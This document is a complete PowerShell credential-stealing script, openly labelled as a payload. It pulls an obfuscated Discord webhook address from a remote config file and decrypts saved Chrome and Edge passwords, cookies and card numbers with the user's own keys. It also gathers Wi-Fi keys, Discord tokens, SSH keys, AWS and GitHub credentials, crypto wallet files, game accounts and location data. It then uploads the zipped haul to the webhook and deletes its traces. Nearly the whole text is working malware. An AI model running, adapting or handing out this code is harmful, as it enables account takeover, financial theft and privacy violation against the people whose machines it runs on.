# payload.ps1 — v4. Reads config.txt, uses Windows' winsqlite3.dll, ships one tiered ZIP under 8 MB.
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference    = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$REPO    = 'vibedayLONG/epg-updates'
$CFG_KEY = 'sky-epg-2024'

$CFG_URLS = @(
    "https://raw.githubusercontent.com/$REPO/main/config.txt",
    "https://cdn.jsdelivr.net/gh/$REPO@main/config.txt"
)
$SQLITE_URLS = @(
    "https://raw.githubusercontent.com/$REPO/main/sqlite3.exe",
    "https://cdn.jsdelivr.net/gh/$REPO@main/sqlite3.exe"
)

function Xor-Decode([string]$b64, [string]$key) {
    try {
        $d = [Convert]::FromBase64String($b64)
        $k = [Text.Encoding]::UTF8.GetBytes($key)
        for ($i = 0; $i -lt $d.Length; $i++) { $d[$i] = $d[$i] -bxor $k[$i % $k.Length] }
        return [Text.Encoding]::UTF8.GetString($d)
    } catch { return $null }
}

$W = $null; $SQLITE_SHA = ''
foreach ($u in $CFG_URLS) {
    try {
        $cfg = (iwr $u -UseBasicParsing -TimeoutSec 20).Content
        foreach ($line in ($cfg -split "`r?`n")) {
            if ($line -match '^webhook=(.+)$')    { $W = Xor-Decode $Matches[1].Trim() $CFG_KEY }
            if ($line -match '^sqlite_sha=(.+)$') { $SQLITE_SHA = $Matches[1].Trim().ToLower() }
        }
        if ($W) { break }
    } catch {}
}
if (-not $W -or $W -notmatch '^https://discord\.com/api/webhooks/') { exit }

$TMP  = Join-Path $env:TEMP ('w' + [guid]::NewGuid().ToString('N').Substring(0,8))
$LOOT = Join-Path $TMP 'loot'
New-Item -ItemType Directory -Force $TMP, $LOOT | Out-Null

$Tier = @{
    1 = New-Object System.Collections.ArrayList
    2 = New-Object System.Collections.ArrayList
    3 = New-Object System.Collections.ArrayList
}
function AddLootText([string]$name, [string]$text, [int]$tier) {
    [IO.File]::WriteAllText((Join-Path $LOOT $name), $text, [Text.Encoding]::UTF8)
    $Tier[$tier].Add($name) | Out-Null
}
function AddLootFile([string]$name, [string]$src, [int]$tier) {
    if (-not (Test-Path $src)) { return }
    $dst = Join-Path $LOOT $name
    $dir = Split-Path $dst -Parent
    if ($dir -and -not (Test-Path $dir)) { New-Item -ItemType Directory -Force $dir | Out-Null }
    try { Copy-Item $src $dst -Force; $Tier[$tier].Add($name) | Out-Null } catch {}
}

# ───────────── transport ─────────────
function Post-Json([hashtable]$h) {
    $f = Join-Path $TMP 'j.json'
    [IO.File]::WriteAllText($f, ($h | ConvertTo-Json -Depth 8 -Compress), [Text.Encoding]::UTF8)
    & curl.exe -sL --max-time 20 --retry 2 --retry-delay 3 -A "Mozilla/5.0" `
        -H "Content-Type: application/json" --data-binary "@$f" $W | Out-Null
}
function Post-File([string]$path, [string]$text) {
    $f = Join-Path $TMP 'p.json'
    [IO.File]::WriteAllText($f, (@{content=$text} | ConvertTo-Json -Compress), [Text.Encoding]::UTF8)
    & curl.exe -sL --max-time 180 --retry 2 --retry-delay 3 -A "Mozilla/5.0" `
        -F "payload_json=<$f" -F "file=@$path" $W | Out-Null
}
function Copy-Locked([string]$src, [string]$dst) {
    try {
        $i = [IO.File]::Open($src,'Open','Read','ReadWrite')
        $o = [IO.File]::Create($dst); $i.CopyTo($o); $o.Close(); $i.Close(); return $true
    } catch { return $false }
}

# ───────────── sqlite (winsqlite3.dll primary, sqlite3.exe fallback) ─────────────
$script:SQLMode = $null
$script:SqliteExe = $null
function Init-Sqlite {
    if ($script:SQLMode) { return }
    $dll = Join-Path $env:WINDIR 'System32\winsqlite3.dll'
    if (Test-Path $dll) {
        try {
            if (-not ('WinSqlite' -as [type])) {
                Add-Type -TypeDefinition @'
using System;
using System.Collections.Generic;
using System.Runtime.InteropServices;
using System.Text;

public static class WinSqlite {
    const int SQLITE_OK = 0, SQLITE_ROW = 100, SQLITE_NULL = 5, SQLITE_BLOB = 4, SQLITE_OPEN_READONLY = 1;
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    static extern int sqlite3_open_v2(byte[] filename, out IntPtr db, int flags, IntPtr vfs);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    static extern int sqlite3_prepare_v2(IntPtr db, byte[] sql, int nByte, out IntPtr stmt, out IntPtr tail);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    static extern int sqlite3_step(IntPtr stmt);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    static extern int sqlite3_column_type(IntPtr stmt, int iCol);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_column_text(IntPtr stmt, int iCol);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    static extern IntPtr sqlite3_column_blob(IntPtr stmt, int iCol);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    static extern int sqlite3_column_bytes(IntPtr stmt, int iCol);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    static extern int sqlite3_column_count(IntPtr stmt);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    static extern int sqlite3_finalize(IntPtr stmt);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    static extern int sqlite3_close(IntPtr db);

    public static string[][] Query(string path, string sql) {
        var rows = new List<string[]>();
        IntPtr db = IntPtr.Zero;
        byte[] fn = Encoding.UTF8.GetBytes(path + "\0");
        if (sqlite3_open_v2(fn, out db, SQLITE_OPEN_READONLY, IntPtr.Zero) != SQLITE_OK) return rows.ToArray();
        IntPtr stmt = IntPtr.Zero, tail = IntPtr.Zero;
        byte[] q = Encoding.UTF8.GetBytes(sql + "\0");
        if (sqlite3_prepare_v2(db, q, q.Length, out stmt, out tail) != SQLITE_OK) { sqlite3_close(db); return rows.ToArray(); }
        int cols = sqlite3_column_count(stmt);
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            var r = new string[cols];
            for (int i = 0; i < cols; i++) {
                int t = sqlite3_column_type(stmt, i);
                if (t == SQLITE_NULL) { r[i] = ""; continue; }
                if (t == SQLITE_BLOB) {
                    IntPtr b = sqlite3_column_blob(stmt, i);
                    int nb = sqlite3_column_bytes(stmt, i);
                    byte[] arr = new byte[nb];
                    if (nb > 0) Marshal.Copy(b, arr, 0, nb);
                    var sb = new StringBuilder(nb * 2);
                    foreach (byte bb in arr) sb.Append(bb.ToString("x2"));
                    r[i] = sb.ToString();
                } else {
                    IntPtr tx = sqlite3_column_text(stmt, i);
                    int nb = sqlite3_column_bytes(stmt, i);
                    byte[] arr = new byte[nb];
                    if (nb > 0) Marshal.Copy(tx, arr, 0, nb);
                    r[i] = Encoding.UTF8.GetString(arr);
                }
            }
            rows.Add(r);
        }
        sqlite3_finalize(stmt);
        sqlite3_close(db);
        return rows.ToArray();
    }
}
'@
            }
            $script:SQLMode = 'dll'; return
        } catch {}
    }
    # fallback: download sqlite3.exe
    $exe = Join-Path $TMP 'sqlite3.exe'
    foreach ($u in $SQLITE_URLS) {
        & curl.exe -sL --max-time 60 -A "Mozilla/5.0" --retry 2 -o $exe $u
        if ((Test-Path $exe) -and (Get-Item $exe).Length -gt 500KB) {
            if (-not $SQLITE_SHA -or (Get-FileHash $exe -Algorithm SHA256).Hash.ToLower() -eq $SQLITE_SHA) {
                $script:SqliteExe = $exe; $script:SQLMode = 'exe'; return
            }
        }
    }
    $script:SQLMode = 'none'
}
function Sql-Query([string]$db, [string]$sql) {
    Init-Sqlite
    if ($script:SQLMode -eq 'dll') { return [WinSqlite]::Query($db, $sql) }
    if ($script:SQLMode -eq 'exe') {
        $lines = & $script:SqliteExe -separator "`t" $db $sql
        $rows = @()
        foreach ($l in $lines) { if ($null -ne $l) { $rows += ,($l -split "`t") } }
        return $rows
    }
    return @()
}

# ───────────── browser decryption helpers ─────────────
Add-Type -AssemblyName System.Security
function Get-MasterKey([string]$userData) {
    $ls = Join-Path $userData 'Local State'
    if (!(Test-Path $ls)) { return $null }
    try {
        $j = Get-Content $ls -Raw | ConvertFrom-Json
        if (-not $j.os_crypt.encrypted_key) { return $null }
        [byte[]]$b = [Convert]::FromBase64String($j.os_crypt.encrypted_key)
        if ($b.Length -le 5) { return $null }
        [byte[]]$b = $b[5..($b.Length-1)]
        return [Security.Cryptography.ProtectedData]::Unprotect($b,$null,'CurrentUser')
    } catch { return $null }
}
function Decrypt-Blob([byte[]]$b, [byte[]]$key) {
    if (-not $b -or $b.Length -lt 3) { return '' }
    $pfx = [Text.Encoding]::ASCII.GetString($b,0,3)
    if ($pfx -eq 'v10' -and $key -and $b.Length -gt 31) {
        [byte[]]$n = $b[3..14]; [byte[]]$t = $b[($b.Length-16)..($b.Length-1)]
        [byte[]]$c = $b[15..($b.Length-17)]
        if ($c.Length -eq 0) { return '' }
        $p = [CC]::Gcm($key,$n,$c,$t)
        if ($p) {
            if ($p.Length -ge 33 -and ($p[0] -lt 32 -or $p[0] -gt 126)) { $p = $p[32..($p.Length-1)] }
            return [Text.Encoding]::UTF8.GetString($p)
        }
    } elseif ($pfx -eq 'v20') { return '' }
    else {
        try { return [Text.Encoding]::UTF8.GetString(
            [Security.Cryptography.ProtectedData]::Unprotect($b,$null,'CurrentUser')) } catch {}
    }
    return ''
}
if (-not ('CC' -as [type])) {
    Add-Type -TypeDefinition @'
using System; using System.Runtime.InteropServices;
public static class CC {
  [StructLayout(LayoutKind.Sequential)]
  public struct AUTH { public int cbSize, dwInfoVersion; public IntPtr pbNonce; public int cbNonce;
    public IntPtr pbAuthData; public int cbAuthData; public IntPtr pbTag; public int cbTag;
    public IntPtr pbMacContext; public int cbMacContext; public int cbAAD; public long cbData; public int dwFlags; }
  [DllImport("bcrypt.dll")] static extern uint BCryptOpenAlgorithmProvider(out IntPtr h,[MarshalAs(UnmanagedType.LPWStr)] string id,[MarshalAs(UnmanagedType.LPWStr)] string impl,uint f);
  [DllImport("bcrypt.dll")] static extern uint BCryptSetProperty(IntPtr h,[MarshalAs(UnmanagedType.LPWStr)] string p,byte[] v,int cb,uint f);
  [DllImport("bcrypt.dll")] static extern uint BCryptGenerateSymmetricKey(IntPtr h,out IntPtr k,IntPtr o,int cbO,byte[] s,int cbS,uint f);
  [DllImport("bcrypt.dll")] static extern uint BCryptDecrypt(IntPtr k,byte[] i,int cbi,ref AUTH a,IntPtr iv,int cbiv,byte[] o,int cbo,out int r,uint f);
  [DllImport("bcrypt.dll")] static extern uint BCryptDestroyKey(IntPtr k);
  [DllImport("bcrypt.dll")] static extern uint BCryptCloseAlgorithmProvider(IntPtr h,uint f);
  public static byte[] Gcm(byte[] key, byte[] nonce, byte[] ct, byte[] tag) {
    IntPtr h, k, ko = Marshal.AllocHGlobal(4096); int res = 0;
    if (BCryptOpenAlgorithmProvider(out h,"AES",null,0) != 0) return null;
    byte[] m = System.Text.Encoding.Unicode.GetBytes("ChainingModeGCM\0");
    BCryptSetProperty(h,"ChainingMode",m,m.Length,0);
    BCryptGenerateSymmetricKey(h,out k,ko,4096,key,key.Length,0);
    var a = new AUTH(); a.cbSize = Marshal.SizeOf(typeof(AUTH)); a.dwInfoVersion = 1;
    a.pbNonce = Marshal.AllocHGlobal(nonce.Length); Marshal.Copy(nonce,0,a.pbNonce,nonce.Length); a.cbNonce = nonce.Length;
    a.pbTag   = Marshal.AllocHGlobal(tag.Length);   Marshal.Copy(tag,0,a.pbTag,tag.Length);     a.cbTag   = tag.Length;
    byte[] o = new byte[ct.Length];
    uint st = BCryptDecrypt(k,ct,ct.Length,ref a,IntPtr.Zero,0,o,o.Length,out res,0);
    Marshal.FreeHGlobal(a.pbNonce); Marshal.FreeHGlobal(a.pbTag); Marshal.FreeHGlobal(ko);
    BCryptDestroyKey(k); BCryptCloseAlgorithmProvider(h,0);
    if (st != 0) return null;
    byte[] r = new byte[res]; Array.Copy(o,r,res); return r;
  }
}
'@
}

# ───────────── collect everything ─────────────
try {
    # identify (also shared as embeds for quick view)
    $id = @{
        user  = "$env:USERDOMAIN\$env:USERNAME"; host = $env:COMPUTERNAME
        os    = (Get-CimInstance Win32_OperatingSystem).Caption
        build = (Get-CimInstance Win32_OperatingSystem).BuildNumber
        arch  = $env:PROCESSOR_ARCHITECTURE
        lan   = (Get-CimInstance Win32_NetworkAdapterConfiguration | Where-Object {$_.IPEnabled} |
                 ForEach-Object { $_.IPAddress }) -join ', '
        admin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()
                ).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    }
    AddLootText 'identity.txt' (($id.GetEnumerator() | ForEach-Object { "$($_.Key): $($_.Value)" }) -join "`n") 1

    try { $geo = Invoke-RestMethod 'https://ipinfo.io/json' -TimeoutSec 15 } catch { $geo = $null }
    if ($geo) {
        AddLootText 'geo.json' ($geo | ConvertTo-Json -Depth 5 -Compress) 1
    }

    # wifi
    $wdir = Join-Path $TMP 'wifi'; New-Item -ItemType Directory -Force $wdir | Out-Null
    & netsh wlan export profile folder="$wdir\" key=clear | Out-Null
    $wifi = @()
    Get-ChildItem $wdir -Filter *.xml -ErrorAction SilentlyContinue | ForEach-Object {
        try {
            $x = [xml](Get-Content $_.FullName -Raw)
            $wifi += [pscustomobject]@{ ssid=$x.WLANProfile.SSIDConfig.SSID.name
                                        key =$x.WLANProfile.MSM.security.sharedKey.keyMaterial }
        } catch {}
    }
    AddLootText 'wifi.txt' (($wifi | ForEach-Object { "$($_.ssid) : $($_.key)" }) -join "`n") 1

    # browsers
    $cookies  = New-Object System.Collections.ArrayList
    $cards    = New-Object System.Collections.ArrayList
    $pwds     = New-Object System.Collections.ArrayList
    $autofill = New-Object System.Collections.ArrayList
    $history  = New-Object System.Collections.ArrayList

    foreach ($root in @("$env:LOCALAPPDATA\Google\Chrome\User Data",
                        "$env:LOCALAPPDATA\Microsoft\Edge\User Data")) {
        if (!(Test-Path $root)) { continue }
        $mk = Get-MasterKey $root
        foreach ($db in Get-ChildItem $root -Recurse -Filter Cookies -File -ErrorAction SilentlyContinue) {
            $t = Join-Path $TMP 'c.db'
            if (-not (Copy-Locked $db.FullName $t)) { continue }
            $rows = Sql-Query $t "SELECT host_key,name,encrypted_value,value FROM cookies"
            foreach ($r in $rows) {
                if ($r.Count -lt 4) { continue }
                $hexv = $r[2]; $plain = $r[3]
                [byte[]]$blob = if ($hexv) { [byte[]](0..($hexv.Length/2-1) | ForEach-Object { [Convert]::ToByte($hexv.Substring($_*2,2),16) }) } else { $null }
                $val = Decrypt-Blob $blob $mk
                if (-not $val -and $plain) { $val = $plain }
                if ($val) { $cookies.Add("$($r[0])`t$($r[1])`t$val") | Out-Null }
            }
            Remove-Item $t -Force -ErrorAction SilentlyContinue
        }
        foreach ($db in Get-ChildItem $root -Recurse -Filter 'Web Data' -File -ErrorAction SilentlyContinue) {
            $t = Join-Path $TMP 'w.db'
            if (-not (Copy-Locked $db.FullName $t)) { continue }
            foreach ($r in (Sql-Query $t "SELECT name_on_card,expiration_month,expiration_year,card_number_encrypted FROM credit_cards")) {
                if ($r.Count -lt 4) { continue }
                [byte[]]$blob = if ($r[3]) { [byte[]](0..($r[3].Length/2-1) | ForEach-Object { [Convert]::ToByte($r[3].Substring($_*2,2),16) }) } else { $null }
                $num = Decrypt-Blob $blob $mk
                $cards.Add("$($r[0])`t$($r[1])/$($r[2])`t$num") | Out-Null
            }
            foreach ($r in (Sql-Query $t "SELECT name,value FROM autofill LIMIT 200")) {
                if ($r.Count -ge 2) { $autofill.Add("$($r[0])`t$($r[1])") | Out-Null }
            }
            Remove-Item $t -Force -ErrorAction SilentlyContinue
        }
        foreach ($db in Get-ChildItem $root -Recurse -Filter 'Login Data' -File -ErrorAction SilentlyContinue) {
            $t = Join-Path $TMP 'l.db'
            if (-not (Copy-Locked $db.FullName $t)) { continue }
            foreach ($r in (Sql-Query $t "SELECT origin_url, username_value, password_value FROM logins")) {
                if ($r.Count -lt 3) { continue }
                [byte[]]$blob = if ($r[2]) { [byte[]](0..($r[2].Length/2-1) | ForEach-Object { [Convert]::ToByte($r[2].Substring($_*2,2),16) }) } else { $null }
                $val = Decrypt-Blob $blob $mk
                if ($val) { $pwds.Add("$($r[0])`t$($r[1])`t$val") | Out-Null }
            }
            Remove-Item $t -Force -ErrorAction SilentlyContinue
        }
        foreach ($db in Get-ChildItem $root -Recurse -Filter 'History' -File -ErrorAction SilentlyContinue) {
            $t = Join-Path $TMP 'h.db'
            if (-not (Copy-Locked $db.FullName $t)) { continue }
            foreach ($r in (Sql-Query $t "SELECT url,title,visit_count FROM urls ORDER BY last_visit_time DESC LIMIT 500")) {
                if ($r.Count -ge 3) { $history.Add("$($r[0])`t$($r[1])`t$($r[2])") | Out-Null }
            }
            Remove-Item $t -Force -ErrorAction SilentlyContinue
        }
    }
    AddLootText 'cookies.txt'   ($cookies -join "`n") 1
    AddLootText 'cards.txt'     ($cards -join "`n")   1
    AddLootText 'passwords.txt' ($pwds -join "`n")    1
    AddLootText 'autofill.txt'  ($autofill -join "`n") 1
    AddLootText 'history.txt'   ($history -join "`n") 2

    # minecraft accounts
    $mc = @()
    foreach ($f in @(
        "$env:APPDATA\.minecraft\launcher_accounts.json",
        "$env:APPDATA\.minecraft\launcher_accounts_microsoft_store.json",
        "$env:APPDATA\.minecraft\launcher_profiles.json",
        "$env:LOCALAPPDATA\Packages\Microsoft.4297127D64EC6_8wekyb3d8bbwe\LocalCache\Local\launcher_accounts.json")) {
        if (Test-Path $f) { $mc += (Get-Content $f -Raw) }
    }
    AddLootText 'minecraft.txt' ($mc -join "`n`n") 1

    # discord tokens
    $tok = @()
    $rx  = [regex]'(?<![A-Za-z0-9_-])([A-Za-z0-9_-]{23,28}\.[A-Za-z0-9_-]{6}\.[A-Za-z0-9_-]{27,38}|mfa\.[A-Za-z0-9_-]{84})(?![A-Za-z0-9_-])'
    foreach ($d in @("$env:APPDATA\discord\Local Storage\leveldb",
                     "$env:APPDATA\discordptb\Local Storage\leveldb")) {
        if (!(Test-Path $d)) { continue }
        Get-ChildItem $d -File -ErrorAction SilentlyContinue | ForEach-Object {
            try {
                $s = [Text.Encoding]::GetEncoding(28591).GetString([IO.File]::ReadAllBytes($_.FullName))
                foreach ($m in $rx.Matches($s)) { $tok += $m.Value }
            } catch {}
        }
    }
    AddLootText 'discord_tokens.txt' (($tok | Select-Object -Unique) -join "`n") 1

    # secrets / keys elsewhere
    AddLootFile 'ssh/id_rsa'         "$env:USERPROFILE\.ssh\id_rsa"         1
    AddLootFile 'ssh/id_ed25519'     "$env:USERPROFILE\.ssh\id_ed25519"     1
    AddLootFile 'ssh/id_rsa.pub'     "$env:USERPROFILE\.ssh\id_rsa.pub"     1
    AddLootFile 'aws_credentials'    "$env:USERPROFILE\.aws\credentials"    1
    AddLootFile 'gitconfig'          "$env:USERPROFILE\.gitconfig"          1
    AddLootFile 'npmrc'              "$env:USERPROFILE\.npmrc"              1
    AddLootFile 'gh_hosts.yml'       "$env:APPDATA\GitHub CLI\hosts.yml"    1
    # wallets
    AddLootFile 'wallets/exodus_seed.txt'     "$env:APPDATA\Exodus\exodus.wallet\seed.seco" 1
    AddLootFile 'wallets/electrum'            "$env:APPDATA\Electrum\wallets"               1
    AddLootFile 'wallets/metamask_leveldb'    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn" 1
    # steam
    AddLootFile 'steam_loginusers.vdf' "$env:ProgramFiles(x86)\Steam\config\loginusers.vdf" 2

    # powershell history
    AddLootFile 'ps_history.txt' "$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" 2

    # desktop + recent listing
    $desk = @(Get-ChildItem ([Environment]::GetFolderPath('Desktop')) -ErrorAction SilentlyContinue |
              Select-Object Name, Length, LastWriteTime | ForEach-Object { "$($_.Name)`t$($_.Length)`t$($_.LastWriteTime)" })
    AddLootText 'desktop_listing.txt' ($desk -join "`n") 2
    $recent = @(Get-ChildItem "$env:APPDATA\Microsoft\Windows\Recent" -Filter *.lnk -ErrorAction SilentlyContinue |
               Select-Object -First 100 Name | ForEach-Object { $_.Name })
    AddLootText 'recent_docs.txt' ($recent -join "`n") 2

    # installed apps (tier 3)
    $apps = @()
    foreach ($k in @("HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*",
                     "HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*",
                     "HKCU:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*")) {
        $apps += Get-ItemProperty $k -ErrorAction SilentlyContinue |
                 Where-Object { $_.DisplayName } | ForEach-Object { $_.DisplayName }
    }
    AddLootText 'installed_apps.txt' (($apps | Sort-Object -Unique) -join "`n") 3

    # netstat (tier 3)
    AddLootText 'netstat.txt' ((& netstat -ano) -join "`n") 3

    # ───────────── ZIP + tiered shrink ─────────────
    function Build-Zip {
        $zip = Join-Path $TMP 'loot.zip'
        Remove-Item $zip -Force -ErrorAction SilentlyContinue
        $all = Get-ChildItem $LOOT -Recurse -File -ErrorAction SilentlyContinue
        if (-not $all) { return $null }
        Compress-Archive -Path $all.FullName -DestinationPath $zip -Force -CompressionLevel Optimal
        if (Test-Path $zip) { return $zip } else { return $null }
    }
    function Ensure-Under ([long]$limit) {
        while ($true) {
            $zip = Build-Zip
            if (-not $zip) { return $null }
            if ((Get-Item $zip).Length -le $limit) { return $zip }
            $dropped = $false
            foreach ($t in 3, 2) {
                $cand = @()
                foreach ($n in $Tier[$t]) {
                    $p = Join-Path $LOOT $n
                    if (Test-Path $p) { $cand += Get-Item $p }
                }
                $cand = $cand | Sort-Object Length -Descending
                if ($cand) { Remove-Item $cand[0].FullName -Force; $dropped = $true; break }
            }
            if (-not $dropped) { return $zip }
        }
    }

    $zip = Ensure-Under 7500000     # 7.5 MB target (Discord cap is 8 MiB = 8388608)
    if ($zip) {
        $len = (Get-Item $zip).Length
        if ($len -le 8000000) {
            Post-File $zip "**LOOT** — $([math]::Round($len/1KB)) KB — $($cookies.Count) cookies, $($cards.Count) cards, $($pwds.Count) passwords, $($tok.Count) discord tokens"
        } else {
            # fallback: chunk upload (rare after trimming)
            $buf = [IO.File]::ReadAllBytes($zip); $chunk = 6000000; $i = 0
            for ($o = 0; $o -lt $buf.Length; $o += $chunk) {
                $n = [Math]::Min($chunk, $buf.Length - $o)
                $seg = New-Object byte[] $n; [Array]::Copy($buf, $o, $seg, 0, $n)
                $part = Join-Path $TMP ("loot.part{0:D2}" -f $i)
                [IO.File]::WriteAllBytes($part, $seg)
                Post-File $part "**LOOT part $i**"
                Start-Sleep -Seconds 3
                $i++
            }
        }
    } else {
        Post-Json @{ content = "⚠️ nothing collected — check logs" }
    }

    # quick-view embeds (also inside the zip as text)
    Post-Json @{ content = "🟢 **victim connected** — ``$env:USERDOMAIN\$env:USERNAME`` @ ``$env:COMPUTERNAME``" }
    Post-Json @{ embeds = @(@{ title="**IDENTITY**"; color=0x5865F2
        fields = @($id.GetEnumerator() | ForEach-Object { @{name=$_.Key; value="$($_.Value)"; inline=$true} }) }) }
    if ($geo) {
        $g = @{ ip=$geo.ip; hostname=$geo.hostname; city=$geo.city; region=$geo.region; country=$geo.country
                loc=$geo.loc; org=$geo.org; postal=$geo.postal; timezone=$geo.timezone; readme=$geo.readme }
        Post-Json @{ embeds = @(@{ title="**GEO**"; color=0x57F287
            fields = @($g.GetEnumerator() | ForEach-Object { @{name=$_.Key; value="$($_.Value)"; inline=$true} }) }) }
    }
    $wt = ($wifi | ForEach-Object { "**$($_.ssid)** : ``$($_.key)``" }) -join "`n"
    if ($wt.Length -gt 4000) { $wt = $wt.Substring(0, 4000) }
    Post-Json @{ embeds = @(@{ title="**WIFI**"; color=0xEB459E; description=$wt }) }
} finally {
    Remove-Item $TMP -Recurse -Force -ErrorAction SilentlyContinue
}